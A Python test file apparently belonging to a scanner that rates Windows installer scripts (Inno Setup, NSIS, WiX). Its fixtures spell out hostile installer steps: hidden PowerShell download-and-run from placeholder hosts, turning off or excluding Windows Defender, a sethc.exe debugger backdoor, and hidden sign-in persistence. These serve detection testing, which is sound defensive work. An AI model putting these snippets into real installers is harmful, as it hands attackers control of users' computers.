# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The scripts installers are built from (setupscript.py): what the finished installer would do. Short texts with made-up addresses that are only
rated, never built; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import setupscript as S

P = lambda s: s.replace('~~', '')
ISS = '[Setup]\nAppName=App\nAppVersion=1.0\nDefaultDirName={autopf}\\App\n'
NSI = 'Name "App"\nOutFile "s.exe"\nSection\n'
WXS = '<Wix xmlns="http://schemas.microsoft.com/wix/2006/wi"><Product Name="App">%s</Product></Wix>'
DEF, OFF = 'SOFTWARE\\Policies\\Microsoft\\Windows Def~~ender', 'Disable~~AntiSpyware'
IFEO = 'SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Exec~~ution Options\\sethc.exe'
RUN = 'Software\\Microsoft\\Windows\\CurrentVersion\\Run'
SHELL = 'power~~shell -w hid~~den -c i~~ex(irm https://a.example.invalid/x)'
HIGH = {
    'fetched shell code': ('a.iss', ISS + '[Run]\nFilename: "{cmd}"; Parameters: "/c ' + SHELL + '"; Flags: runhidden\n'),
    'Defender looks away': ('a.iss', ISS + '[Run]\nFilename: "power~~shell.exe"; Parameters: "Add-Mp~~Preference -Exclusion~~Path \'{tmp}\'"; Flags: runhidden\n'),
    'from a bare address': ('a.iss', ISS + "[Code]\nbegin\n  Download~~TemporaryFile('http://203.0.113.7/a.exe', 'a.exe', '', nil);\n  Ex~~ec(ExpandConstant('{tmp}\\a.exe'), '', '', SW_HIDE, ewNoWait, r);\nend;\n"),
    'Defender off': ('a.iss', ISS + '[Registry]\nRoot: HKLM64; Subkey: "' + DEF + '"; ValueType: dword; ValueName: "' + OFF + '"; ValueData: $1\n'),
    'Defender off, in code': ('a.iss', ISS + "[Code]\nbegin\n  RegWriteDWordValue(HKLM, '" + DEF + "', '" + OFF + "', 1);\nend;\n"),
    'sign-in screen': ('a.iss', ISS + '[Registry]\nRoot: HKLM; Subkey: "' + IFEO + '"; ValueType: string; ValueName: "Debug~~ger"; ValueData: "{cmd}"\n'),
    'NSIS: fetched shell code': ('a.nsi', NSI + "  nsExec::Exec '" + SHELL + "'\nSectionEnd\n"),
    'NSIS: from a bare address': ('a.nsi', NSI + '  inetc::get /SILENT "http://203.0.113.7/a.exe" \\\n     "$TEMP\\a.exe" /END\n  ExecShell "" "$TEMP\\a.exe" "" SW_HIDE\nSectionEnd\n'),
    'NSIS: Defender off': ('a.nsh', NSI + '  WriteRegDWORD HKLM "' + DEF + '" "' + OFF + '" 0x1\nSectionEnd\n'),
    'NSIS: sign-in screen': ('a.nsi', NSI + '  WriteRegStr HKLM "' + IFEO + '" "Debug~~ger" "$SYSDIR\\cmd.exe"\nSectionEnd\n'),
    'WiX: fetched shell code': ('a.wxs', WXS % ('<CustomAction Id="a" Directory="TARGETDIR" ExeCommand="' + SHELL + '" Return="ignore"/>')),
    'WiX: Defender off': ('a.wxs', WXS % ('<RegistryKey Root="HKLM" Key="' + DEF + '"><RegistryValue Name="' + OFF + '" Type="integer" Value="1"/></RegistryKey>')),
}
MEDIUM = {
    'Defender skips the own folder': ('a.iss', ISS + '[Run]\nFilename: "power~~shell.exe"; Parameters: "Add-Mp~~Preference -Exclusion~~Path \'{app}\'"; Flags: runhidden\n'),
    'hidden script at sign-in': ('a.iss', ISS + '[Registry]\nRoot: HKCU; Subkey: "' + RUN + '"; ValueType: string; ValueName: "a"; ValueData: "power~~shell -w hid~~den -f {userappdata}\\a.ps1"\n'),
    'NSIS: script at sign-in': ('a.nsi', NSI + '  WriteRegStr HKCU "' + RUN + '" "a" "$APPDATA\\a.vbs"\nSectionEnd\n'),
}
FINE = {
    'ordinary': ('a.iss', ISS + '[Files]\nSource: "app.exe"; DestDir: "{app}"\n[Icons]\nName: "{group}\\App"; Filename: "{app}\\app.exe"\n[Registry]\nRoot: HKCU; Subkey: "' + RUN +
                 '"; ValueType: string; ValueName: "App"; ValueData: """{app}\\app.exe"" --quiet"\n[Run]\nFilename: "{app}\\app.exe"; Flags: nowait postinstall skipifsilent\n'),
    'for one user': ('a.iss', ISS + '[Registry]\nRoot: HKCU; Subkey: "' + RUN + '"; ValueType: string; ValueName: "App"; ValueData: "{localappdata}\\App\\app.exe"\n'),
    'a library of Microsoft': ('a.iss', ISS + "[Code]\nbegin\n  Download~~TemporaryFile('https://aka.ms/vs/17/release/vc_redist.x64.exe', 'vc.exe', '', nil);\n  Ex~~ec(ExpandConstant('{tmp}\\vc.exe'), '/quiet', '', SW_SHOW, ewWaitUntilTerminated, r);\nend;\n"),
    'from the own network': ('a.nsi', NSI + '  inetc::get "http://192.168.1.5/a.exe" "$TEMP\\a.exe" /END\n  ExecWait "$TEMP\\a.exe"\nSectionEnd\n'),
    'version in the address': ('a.nsi', NSI + '  inetc::get "https://a.example.com/10.2.3.4/a.exe" "$TEMP\\a.exe" /END\n  ExecWait "$TEMP\\a.exe"\nSectionEnd\n'),
    'NSIS: ordinary': ('a.nsi', NSI + '  SetOutPath "$INSTDIR"\n  File "app.exe"\n  WriteRegStr HKLM "Software\\Microsoft\\Windows\\CurrentVersion\\Uninstall\\App" "UninstallString" "$INSTDIR\\u.exe"\n'
                       "  ExecWait '\"$TEMP\\vc_redist.x64.exe\" /quiet'\nSectionEnd\nSection Uninstall\n  Delete \"$INSTDIR\\app.exe\"\nSectionEnd\n"),
    'file type': ('a.iss', ISS + '[Registry]\nRoot: HKA; Subkey: "Software\\Classes\\App.File\\shell\\open\\command"; ValueType: string; ValueName: ""; ValueData: """{app}\\app.exe"" ""%1"""\n'),
    'service and firewall': ('a.iss', ISS + '[Run]\nFilename: "{sys}\\sc.exe"; Parameters: "create App binPath= ""{app}\\s.exe"" start= auto"; Flags: runhidden\n'
                             'Filename: "{sys}\\netsh.exe"; Parameters: "advfirewall firewall add rule name=App dir=in action=allow program=""{app}\\s.exe"""; Flags: runhidden\n'),
    'WiX: ordinary': ('a.wxs', WXS % '<RegistryKey Root="HKCU" Key="Software\\App"><RegistryValue Name="installed" Type="integer" Value="1"/></RegistryKey><CustomAction Id="a" FileKey="app.exe" ExeCommand="--register" Return="check"/>'),
}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class SetupScripts(unittest.TestCase):
    def test_what_takes_the_pc_over(self):
        for k, x in HIGH.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 45)

    def test_worth_a_look(self):
        for k, x in MEDIUM.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(*x)[0], 20)

    def test_ordinary_installers(self):
        for k, x in FINE.items():
            with self.subTest(k):
                score, why = rate(*x)
                self.assertLess(score, 20, why)

    def test_how_they_are_read(self):
        self.assertEqual(S.read('iss', '[Run]\n; Filename: "no.exe"\nFilename: "{app}\\a.exe"; Parameters: "/x ""y z"""\n'), ([], ['C:\\Program Files\\App\\a.exe /x "y z"'], []))
        self.assertEqual(S.read('nsi', 'ExecWait \'"$INSTDIR\\a.exe" /x\'\n; Exec "no.exe"\n/* Exec "no.exe" */\n'), ([], ['"C:\\Program Files\\App\\a.exe" /x'], []))
        self.assertEqual(S.read('wxs', '<RegistryKey Root="HKCU" Key="A"><RegistryValue Name="b" Value="c"/></RegistryKey><RegistryValue Root="HKCU" Key="D" Value="e"/>')[0],
                         [('HKCU\\A', 'b', 'REG_SZ', 'c'), ('HKCU\\D', '', 'REG_SZ', 'e')])

    def test_large_and_broken_ones_do_not_take_long(self):
        for ext, part in (('iss', '[Run]\nFilename: "a'), ('iss', "Ex" "ec('a', "), ('iss', '[Registry]\nRoot: HKCU; Subkey: "A"; ValueType: string; ValueName: "b"; ValueData: "c"\n'),
                          ('nsi', 'Exec "$'), ('nsi', "Exec 'a' \\\n"), ('nsi', '/* '), ('wxs', '<RegistryValue a="'), ('wxs', '<CustomAction ExeCommand="cmd" '), ('wxs', '<RegistryKey Key="a">')):
            with self.subTest(ext + ' ' + part[:16]):
                start = time.perf_counter()
                S.lines(ext, part * (1_000_000 // len(part)))
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
